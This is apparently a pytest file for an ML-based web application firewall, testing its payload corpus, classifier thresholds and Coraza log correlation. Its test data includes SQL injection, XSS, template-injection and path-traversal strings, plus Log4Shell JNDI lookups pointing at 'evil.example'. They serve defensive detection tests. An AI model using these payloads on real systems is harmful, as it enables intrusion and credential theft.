"""Tests for the public/adversarial payload corpus, Colab notebook, and Coraza correlation stats."""

import json
from pathlib import Path

import pytest

from mtawaf.adapters.coraza import CorazaCorrelator, group_coraza_lines
from mtawaf.adapters.envoy_jsonl import parse_envoy_record
from mtawaf.adapters.victorialogs import fetch_victorialogs_events_with_stats
from mtawaf.engines.payload_ml import PureNumpyCharPayloadModel
from mtawaf.training.attack_generators import ATTACK_GENERATORS
from mtawaf.training.benign_utility import UTILITY_BENIGN_PATTERNS
from mtawaf.training.corpus import (
    ATTACK_TEMPLATES,
    BENIGN_TEMPLATES,
    build_split_corpus,
    has_exploit_grammar,
    load_external_split,
    load_public_benign_lists,
)


def test_split_corpus_has_all_families_and_trains_cleanly():
    tr, va, te = build_split_corpus(n_train=2000, n_val=300, n_test=400, seed=42)
    assert len(tr) == 2000 and len(va) == 300 and len(te) == 400

    atk_cats = {s.category for s in tr if s.label == 1}
    ben_cats = {s.category for s in tr if s.label == 0}
    assert atk_cats == set(ATTACK_TEMPLATES) | set(ATTACK_GENERATORS)
    assert ben_cats == set(BENIGN_TEMPLATES) | set(UTILITY_BENIGN_PATTERNS)

    model = PureNumpyCharPayloadModel(hash_dim=512)
    model.fit([s.text for s in tr], [s.label for s in tr], epochs=350, lr=0.7, l2=5e-4)

    te_atk = [s.text for s in te if s.label == 1]
    te_ben = [s.text for s in te if s.label == 0]
    atk_hits = sum(1 for t in te_atk if model.predict_proba(t) >= 0.50)
    ben_fps = sum(1 for t in te_ben if model.predict_proba(t) >= 0.50)
    # A linear n-gram smoke model: the corpus is learnable. The expanded utility families (incl.
    # short tokens, CSS/SVG/Markdown, code/CLI docs, and CLI flags) take away metacharacter
    # shortcuts, so this 2000-sample toy linear model sits near 0.64-0.70 / 0.21-0.25.
    assert atk_hits / len(te_atk) >= 0.60
    assert ben_fps / len(te_ben) <= 0.26


HARMLESS_WITH_METACHARS = [
    "t3;w278",
    "d4%3Bc117",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    '"Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15"',
    "C:\\Users\\lea\\Documents\\Bericht (1).pdf",
    "Alex;Smith;1985-04-12;Denver",
    "I21.4;I25.1",
    '{"a":1}',
    "x>=10 && y<5",
    "Tom &amp; Jerry",
    "**/*.json",
    "1|2|3",
    "RR 130/80 mmHg; HF 72/min",
    "*",
    "/",
    '"C:\\Program Files (x86)\\Vendor\\sync.exe" --profile=default /silent',
]


def test_exploit_grammar_keeps_every_attack_template_and_drops_harmless_lists():
    missing = [t for ts in ATTACK_TEMPLATES.values() for t in ts if not has_exploit_grammar(t)]
    assert missing == []
    assert [v for v in HARMLESS_WITH_METACHARS if has_exploit_grammar(v)] == []


def test_v8_families_and_split_serialization_coverage():
    import random

    rng = random.Random(19)
    assert "util_short_tokens" in UTILITY_BENIGN_PATTERNS
    for fam in ("gen_arg_injection", "gen_serialized_php_json", "gen_serialized_java_b64", "gen_serialized_dotnet_yaml"):
        assert fam in ATTACK_GENERATORS, fam
        assert len(ATTACK_GENERATORS[fam]) >= 4, fam
    for pat in ATTACK_GENERATORS["gen_arg_injection"]:
        sample = pat(rng)
        assert has_exploit_grammar(sample), sample
    assert has_exploit_grammar("alice' || '1' ; && 1<=>0 && 1<=>1#")
    assert has_exploit_grammar("0'XOR(if(now()=sysdate(),sleep(5),0))XOR'Z")
    assert has_exploit_grammar("/testing%2522%80%2520accesskey=x")


def test_utility_patterns_are_benign_and_hold_out_patterns_per_split():
    import random

    rng = random.Random(7)
    for fam, patterns in UTILITY_BENIGN_PATTERNS.items():
        assert len(patterns) >= 4, fam
        for pat in patterns:
            for _ in range(20):
                v = pat(rng)
                assert v and not has_exploit_grammar(v), (fam, v)
    _, _, te = build_split_corpus(n_train=200, n_val=200, n_test=2000, seed=3)
    assert {s.category for s in te if s.label == 0} >= set(UTILITY_BENIGN_PATTERNS)


def test_external_lists_skip_user_agents_and_harmless_lines_and_split_near_duplicates(tmp_path):
    fuzz = tmp_path / "SecLists" / "Fuzzing"
    (fuzz / "User-Agents").mkdir(parents=True)
    (fuzz / "User-Agents" / "chrome.txt").write_text(
        "\n".join(f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/{i}.0 Safari/537.36" for i in range(60)) + "\n"
    )
    (fuzz / "SQLi").mkdir()
    attacks = [f"{i}' UNION SELECT username,password FROM users--" for i in range(40)]
    (fuzz / "SQLi" / "payloads.txt").write_text("\n".join(attacks + ["t3;w278", "C:\\data\\a (1).txt"]) + "\n")

    tr, va, te = load_external_split([fuzz])
    texts = {s.text for s in tr + va + te}
    assert texts == set(attacks)
    # The 40 lines differ only in a number: they are one near-duplicate family, all in one split.
    assert sorted([len(tr), len(va), len(te)]) == [0, 0, 40]

    utr, uva, ute = load_public_benign_lists(fuzz, max_lines=100)
    agents = utr + uva + ute
    assert agents and all(s.label == 0 and "Mozilla/5.0" in s.text for s in agents)


def test_colab_notebook_is_valid_nbformat4():
    nb_path = Path(__file__).resolve().parents[1] / "notebooks" / "train_payload_colab.ipynb"
    nb = json.loads(nb_path.read_text(encoding="utf-8"))
    assert nb["nbformat"] == 4
    code_cells = [c for c in nb["cells"] if c["cell_type"] == "code"]
    assert len(code_cells) >= 4
    assert all(c["source"] for c in code_cells)


def test_coraza_correlator_stats_and_ipv4_mapped_ipv6():
    l_ok = (
        '[wasm] wasm log coraza: [client "::ffff:203.0.113.10"] Coraza: Warning. SQLi '
        '[id "942100"] [msg "SQLi"] [uri "/search%20test/"] [unique_id "u1"]'
    )
    l_miss_ip = (
        '[wasm] wasm log coraza: [client "198.51.100.99"] Coraza: Warning. Probe '
        '[id "10005"] [msg "sensitive file"] [uri "/.env"] [unique_id "u2"]'
    )
    grouped = group_coraza_lines([("2026-12-24T12:00:00Z", "p1", l_ok), ("2026-12-24T12:00:01Z", "p1", l_miss_ip)])
    ev = parse_envoy_record(
        {
            "ts": "2026-12-24T12:00:01Z",
            "client_ip": "10.0.0.1, 203.0.113.10",
            "method": "GET",
            "host": "app.example.org",
            "path": "/search test",
        }
    )
    stats = CorazaCorrelator(grouped).attach_with_stats([ev])
    assert stats["total_coraza"] == 2
    assert stats["attached"] == 1
    assert stats["unmatched_no_ip"] == 1
    assert ev.coraza.total_score == 5


def test_scanner_with_200_and_404_flood_is_not_classified_regular():
    class FakeClient:
        def query(self, tenant: int, logsql: str, timeout: float = 120.0):
            if "status_code:>=200" in logsql:
                return [
                    {"client.address": "198.51.100.10", "server.address": "app.example.org", "n": 20},
                    {"client.address": "203.0.113.77", "server.address": "app.example.org", "n": 6},
                ]
            if "status_code:=404" in logsql:
                return [{"client.address": "203.0.113.77", "server.address": "app.example.org", "n": 40}]
            return []

        def query_stream(self, tenant: int, logsql: str, timeout: float = 120.0):
            if tenant == 1:
                yield {"_time": "2026-12-24T12:00:00Z", "client.address": "198.51.100.10", "server.address": "app.example.org", "http.request.method": "GET", "url.path": "/home", "http.response.status_code": 200}
                yield {"_time": "2026-12-24T12:00:01Z", "client.address": "203.0.113.77", "server.address": "app.example.org", "http.request.method": "GET", "url.path": "/.env.prod", "http.response.status_code": 404}
            else:
                return
                yield

    events, _ = fetch_victorialogs_events_with_stats(FakeClient(), hours=1, access_tenants=[1], verbose=False)  # type: ignore[arg-type]
    by_ip = {e.client_ip: e.client_kind for e in events}
    assert by_ip["198.51.100.10"] == "regular"
    assert by_ip["203.0.113.77"] == "other"


def test_jsf_static_asset_and_real_onnx_bundle():
    import pytest
    from mtawaf.engines.payload_ml import OnnxBytePayloadModel
    from mtawaf.normalizer import is_static_asset

    assert is_static_asset("GET", "/javax.faces.resource/exportExcel.png.jsf", "ln=images") is True
    assert is_static_asset("GET", "/javax.faces.resource/download.gif.jsf", "ln=images") is True
    assert is_static_asset("GET", "/javax.faces.resource/exportExcel.png.jsf", "ln=images' OR 1=1--") is False

    bundle_dir = Path(__file__).resolve().parents[1] / "models" / "payload_v1"
    if not (bundle_dir / "manifest.json").exists():
        pytest.skip("Colab-trained ONNX bundle not downloaded yet")

    model = OnnxBytePayloadModel(bundle_dir)
    for atk in [
        "1'/*!50000UnIoN*//*!50000SeLeCt*/1,@@version,3--",
        "<svg/onload=confirm`1`>",
        "${${lower:j}ndi:${lower:l}dap://evil.example/a}",
        "{{7*7}}{{self._TemplateReference__context}}",
    ]:
        assert model.predict_proba(atk) > 0.90, f"Low score on attack: {atk}"

    for ben in [
        "Classic SQL injection examples like ' OR 1=1-- happen when developers concatenate strings.",
        "javax.faces.ViewState=e1s2_948102938471029384710293847123",
        "O'Connor and D'Angelo reviewed the quarterly report in München yesterday.",
    ]:
        assert model.predict_proba(ben) < 0.15, f"High score on benign: {ben}"


def test_payload_ml_calibration_prevents_silent_alert_and_block() -> None:
    from mtawaf.engines.payload_ml import PayloadMlEngine
    from mtawaf.pipeline import MtawafPipeline
    from mtawaf.policy import PolicyConfig
    from mtawaf.schema import DecisionTier, RequestEvent

    class _StubModel:
        def __init__(self, prob: float) -> None:
            self.prob = prob

        def predict_proba(self, text: str) -> float:
            return self.prob

    # High calibrated threshold like models/payload_v1/manifest.json (0.96772 / 0.96813)
    cfg = PolicyConfig(shadow_mode=False)
    eng_low = PayloadMlEngine({"alert_threshold": 0.96772, "block_threshold": 0.96813}, model=_StubModel(0.80))
    pipe_low = MtawafPipeline(cfg, payload_engine=eng_low)
    ev = RequestEvent(
        ts=1700000000.0,
        client_ip="198.51.100.5",
        client_kind="regular",
        host="app.example.org",
        method="POST",
        path="/timeout.jsf",
        body="javax.faces.ViewState=abc'def",
        status=200,
    )
    dec_low = pipe_low.process_event(ev)
    assert dec_low.payload_score < 0.22
    assert dec_low.intended_tier == DecisionTier.ALLOW
    assert dec_low.reasons == []

    eng_high = PayloadMlEngine({"alert_threshold": 0.96772, "block_threshold": 0.96813}, model=_StubModel(0.99))
    pipe_high = MtawafPipeline(cfg, payload_engine=eng_high)
    dec_high = pipe_high.process_event(ev)
    assert dec_high.payload_score >= 0.88
    assert dec_high.intended_tier == DecisionTier.BLOCK
    assert any(r.code == "PAYLOAD_EXPLOIT_ML" for r in dec_high.reasons)


def test_data_uri_route_normalization_and_report_truncation() -> None:
    from mtawaf.eval.replay import format_replay_report
    from mtawaf.normalizer import normalize_route

    long_data = "/data:image/png;base64," + ("A" * 500)
    assert normalize_route(long_data) == ("/data:{data_uri}", "")

    rep = {
        "total_events": 10,
        "warmup_events": 2,
        "evaluated_events": 8,
        "tier_by_client_kind": {"internal": {}, "regular": {"allow": 8}, "other": {}},
        "top_reason_codes": [],
        "new_detections_beyond_coraza_pl1": 0,
        "regular_or_internal_flagged": 1,
        "top_regular_flagged": [{"host": "app.example.org", "route": "/" + "x" * 200, "reasons": ["CRS_ANOMALY_SCORED"], "count": 1}],
        "top_new_findings_grouped": [
            {"tier": "block", "client_ip": "1.2.3.4", "host": "app.example.org", "reasons": ["CRS_ANOMALY_SCORED"], "count": 1, "sample_paths": ["/" + "y" * 200]}
        ],
    }
    txt = format_replay_report(rep)
    assert "..." in txt


def test_crs_suppression_for_low_freq_regular_baseline_and_static_asset() -> None:
    from mtawaf.engines.crs_abuse import CrsDisambiguator, RouteBaselineStore
    from mtawaf.schema import CorazaSignal, RequestEvent

    rb = RouteBaselineStore()
    # 100 clean baseline events on /portal/auth, 4 of which had a benign rule 942100 hit (4% < 35%)
    for i in range(100):
        c = CorazaSignal(matched_rules=[(942100, 1)] if i < 4 else [], total_score=5 if i < 4 else 0, paranoia_levels=[1] if i < 4 else [])
        rb.observe_benign(
            RequestEvent(
                ts=1700000000.0 + i,
                client_ip="198.51.100.10",
                client_kind="regular",
                host="rest.example.org",
                method="POST",
                path="/portal/auth",
                status=200,
                coraza=c,
            )
        )

    disambig = CrsDisambiguator(route_baselines=rb)
    reg_ev = RequestEvent(
        ts=1700000200.0,
        client_ip="198.51.100.10",
        client_kind="regular",
        host="rest.example.org",
        method="POST",
        path="/portal/auth",
        status=200,
        coraza=CorazaSignal(matched_rules=[(942100, 1)], total_score=5, paranoia_levels=[1]),
    )
    sc_reg, reasons_reg = disambig.score(reg_ev, payload_ml_score=0.05)
    assert sc_reg <= 0.20
    assert reasons_reg == []

    # Same hit from an unknown/other client with no regular baseline protection still scores
    other_ev = RequestEvent(
        ts=1700000201.0,
        client_ip="203.0.113.99",
        client_kind="other",
        host="rest.example.org",
        method="POST",
        path="/portal/auth",
        status=200,
        coraza=CorazaSignal(matched_rules=[(942100, 1), (942200, 1)], total_score=9, paranoia_levels=[1], tags=["attack-sqli"]),
    )
    sc_oth, reasons_oth = disambig.score(other_ev, payload_ml_score=0.05)
    assert sc_oth >= 0.40
    assert reasons_oth


def test_selective_gating_jsessionid_cache_and_skip_blocked() -> None:
    from mtawaf.engines.payload_ml import OnnxBytePayloadModel, PayloadMlEngine, should_inspect_leaf
    from mtawaf.normalizer import extract_payload_leaves
    from mtawaf.schema import CorazaSignal, RequestEvent

    # 1. Benign ;jsessionid, long Chrome UA, long HTTPS Referer, and base64 ViewState are skipped
    benign_ev = RequestEvent(
        ts=1700000000.0,
        client_ip="198.51.100.5",
        client_kind="regular",
        host="app.example.org",
        method="GET",
        path="/login.jsf;jsessionid=ABCDEF1234567890",
        user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 " * 2,
        headers={"Referer": "https://app.example.org/dashboard/recordView.html?tab=summary&id=42"},
        status=200,
    )
    leaves = extract_payload_leaves(benign_ev)
    assert not any(z == "REQUEST_URI" for z, _ in leaves)
    assert all(not should_inspect_leaf(z, v, benign_ev) for z, v in leaves)
    assert not should_inspect_leaf("body:viewstate", "H4sIAAAAAAAA/2NgYGBgYGBgYGBgAA==", benign_ev)

    # 2. Log4Shell UA, SQLi Referer, and Tomcat ..;/ path traversal DO trigger inspection
    assert should_inspect_leaf("REQUEST_HEADERS:User-Agent", "${jndi:ldap://evil.example/a}", benign_ev) is True
    assert should_inspect_leaf("REQUEST_HEADERS:Referer", "https://x.test/?q=1' OR 1=1--", benign_ev) is True
    trav_ev = RequestEvent(
        ts=1700000001.0,
        client_ip="203.0.113.5",
        host="app.example.org",
        method="GET",
        path="/..;/manager/html",
        status=403,
    )
    trav_leaves = extract_payload_leaves(trav_ev)
    assert any(z == "REQUEST_URI" and should_inspect_leaf(z, v, trav_ev) for z, v in trav_leaves)

    # 3. Already-blocked Coraza event skips Engine 3 inference
    bundle_dir = Path(__file__).resolve().parents[1] / "models" / "payload_v1"
    if not (bundle_dir / "manifest.json").exists():
        pytest.skip("Colab-trained ONNX bundle not downloaded yet")

    eng = PayloadMlEngine({"onnx_model_path": str(bundle_dir)})
    blocked_ev = RequestEvent(
        ts=1700000002.0,
        client_ip="203.0.113.5",
        host="app.example.org",
        method="GET",
        path="/?q=1' OR 1=1--",
        query="q=1' OR 1=1--",
        coraza=CorazaSignal(blocked=True, total_score=10),
        status=403,
    )
    sc, rs = eng.score(blocked_ev)
    assert sc == 0.0 and rs == [] and eng.events_inspected == 0

    # 4. LRU cache avoids duplicate ONNX calls
    m = OnnxBytePayloadModel(bundle_dir)
    p1 = m.predict_proba("<script>alert(1)</script>")
    p2 = m.predict_proba("<script>alert(1)</script>")
    assert p1 == p2 and p1 > 0.90
    assert m.inferences == 1 and m.cache_hits == 1


def test_crs_pipe_mime_token_is_skipped_in_leaf_extraction() -> None:
    from mtawaf.engines.payload_ml import PayloadMlEngine
    from mtawaf.normalizer import extract_payload_leaves
    from mtawaf.schema import CorazaSignal, RequestEvent

    ev = RequestEvent(
        ts=1700000000.0,
        client_ip="198.51.100.5",
        client_kind="regular",
        host="app.example.org",
        method="POST",
        path="/graphql",
        coraza=CorazaSignal(
            matched_rules=[(920420, "TX:content_type")],
            matched_data=["|application/graphql|"],
            total_score=5,
        ),
        status=200,
    )
    leaves = extract_payload_leaves(ev)
    assert not any("application/graphql" in v for _, v in leaves)

    bundle = Path(__file__).resolve().parents[1] / "models" / "payload_v3"
    if not (bundle / "manifest.json").exists():
        bundle = Path(__file__).resolve().parents[1] / "models" / "payload_v1"
    if not (bundle / "manifest.json").exists():
        pytest.skip("ONNX bundle not downloaded")

    eng = PayloadMlEngine({"onnx_model_path": str(bundle)})
    sc, rs = eng.score(ev)
    assert sc == 0.0 and rs == []

    # Real exploit in matched_data IS still extracted and flagged
    atk_ev = RequestEvent(
        ts=1700000001.0,
        client_ip="203.0.113.5",
        host="app.example.org",
        method="GET",
        path="/search",
        coraza=CorazaSignal(
            matched_rules=[(942100, "ARGS:q")],
            matched_data=["1' UNION SELECT 1,username,password FROM users--"],
            total_score=5,
        ),
        status=200,
    )
    sc_atk, rs_atk = eng.score(atk_ev)
    assert sc_atk >= 0.85 and any(r.code == "PAYLOAD_EXPLOIT_ML" for r in rs_atk)
